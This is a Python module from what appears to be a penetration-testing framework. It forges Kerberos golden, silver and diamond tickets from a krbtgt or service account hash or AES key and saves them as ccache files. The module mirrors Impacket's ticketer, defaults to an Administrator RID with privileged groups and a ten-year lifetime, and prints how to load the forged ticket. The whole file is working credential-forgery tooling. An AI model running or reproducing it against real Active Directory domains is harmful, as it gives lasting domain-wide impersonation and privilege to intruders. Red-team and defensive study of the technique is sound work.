"""kerberos.ticketer — forge a golden (TGT) or silver (Service Ticket,
with --spn) Kerberos ticket from the krbtgt/service account's own secret,
or a diamond ticket (--request: a real KDC-issued template, customized)
and save it as a ccache file (DESIGN.md §9 P3 "high-impact"). Mirrors
Impacket's ticketer.py — golden/silver/diamond only, not its Sapphire
ticket (-impersonate) path; see proto/ticketer.py's module docstring for
the full list of what's intentionally out of scope.

READ_ONLY: forging from scratch makes zero network calls (pure local
crypto) — same category as get-tgt/get-st's "only a local ccache file is
written" — and --request only ever *requests* a legitimate-looking
template ticket, never writes to AD.
"""
from __future__ import annotations

import os

from froot.core.module import Finding, Module, ModuleContext, ModuleResult, Phase
from froot.core.registry import default_registry
from froot.domains.ad.proto.ticketer import Ticketer, TicketerError, save_ticket


class TicketerModule(Module):
    id = "kerberos.ticketer"
    phase = Phase.CREDACCESS
    attack_ids = ("T1558.001", "T1558.002")
    summary = "Forge a golden/silver ticket from the krbtgt/service secret, or a diamond ticket with --request"
    mirrors = "Impacket ticketer.py"
    requires = ()
    options = (
        (("--as-user",), {"required": True, "help": "username the forged ticket will be for"}),
        (("--domain-sid",), {"required": True, "help": "target domain's SID"}),
        (("--key-nthash",), {"default": None, "help": "krbtgt (golden) or service account's (silver) NT hash"}),
        (("--key-aes",), {"default": None, "help": "krbtgt/service account's AES key (128 or 256-bit hex) — used instead of/with --key-nthash"}),
        (("--spn",), {"default": None, "help": "service/host SPN — omit for a golden ticket (TGT), set for a silver ticket"}),
        (("--groups",), {"default": "513,512,520,518,519", "help": "comma-separated RIDs for the forged PAC's group membership"}),
        (("--extra-sid",), {"default": None, "help": "comma-separated extra SIDs to add to the PAC (e.g. Enterprise Admins of another domain)"}),
        (("--user-id",), {"default": "500", "help": "RID for the forged account (default 500, Administrator)"}),
        (("--old-pac",), {"is_flag": True, "default": False, "help": "use the older PAC layout (no PAC_ATTRIBUTES_INFO/PAC_REQUESTOR)"}),
        (("--duration",), {"default": 87600, "type": int, "help": "ticket lifetime in hours (default 87600 = 10 years)"}),
        (("--request",), {"is_flag": True, "default": False,
                           "help": "diamond ticket: request a real template TGT/TGS first (needs -u/-p or -H), customize only the PAC"}),
        (("--out",), {"default": None, "help": "ccache output path (default: <as-user>.ccache)"}),
    )

    def help_text(self) -> str:
        return super().help_text().replace(f"froot {self.phase.value} ", "froot kerberos ", 1)

    def _build(self, ctx: ModuleContext) -> Ticketer:
        return Ticketer(
            target=ctx.params["as_user"], domain=ctx.auth.domain, domain_sid=ctx.params["domain_sid"],
            key_nthash=ctx.params["key_nthash"], key_aes=ctx.params["key_aes"], spn=ctx.params["spn"],
            groups=ctx.params["groups"], extra_sid=ctx.params["extra_sid"], user_id=ctx.params["user_id"],
            old_pac=ctx.params["old_pac"], duration_hours=ctx.params["duration"],
        )

    def _out_path(self, ctx: ModuleContext) -> str:
        return ctx.params["out"] or f"{ctx.params['as_user']}.ccache"

    def run(self, ctx: ModuleContext) -> ModuleResult:
        out_path = self._out_path(ctx)
        try:
            ticketer = self._build(ctx)
        except TicketerError as exc:
            return ModuleResult(findings=[Finding(summary=f"ticketer failed: {exc}")])

        request_auth = ctx.auth if ctx.params["request"] else None
        dc_ip = ctx.auth.dc_ip or ctx.require_target()
        try:
            forged = ticketer.forge(request_auth=request_auth, dc_ip=dc_ip)
        except TicketerError as exc:
            return ModuleResult(findings=[Finding(summary=f"ticketer failed: {exc}", severity="low")])

        save_ticket(forged, out_path)
        kind = "diamond" if ctx.params["request"] else ("silver" if ctx.params["spn"] else "golden")
        return ModuleResult(
            findings=[
                Finding(
                    summary=f"forged a {kind} ticket for {ctx.params['as_user']}, saved to {out_path} "
                            f"(export KRB5CCNAME={os.path.abspath(out_path)} to use it with -k)",
                    severity="critical", data={"path": out_path, "kind": kind},
                )
            ]
        )

    def dry_run(self, ctx: ModuleContext) -> ModuleResult:
        out_path = self._out_path(ctx)
        try:
            self._build(ctx)
        except TicketerError as exc:
            return ModuleResult(findings=[Finding(summary=f"ticketer failed: {exc}")])
        kind = "diamond" if ctx.params["request"] else ("silver" if ctx.params["spn"] else "golden")
        return ModuleResult(
            findings=[Finding(summary=f"would forge a {kind} ticket for {ctx.params['as_user']} and save it to {out_path}")]
        )


default_registry.register(TicketerModule())
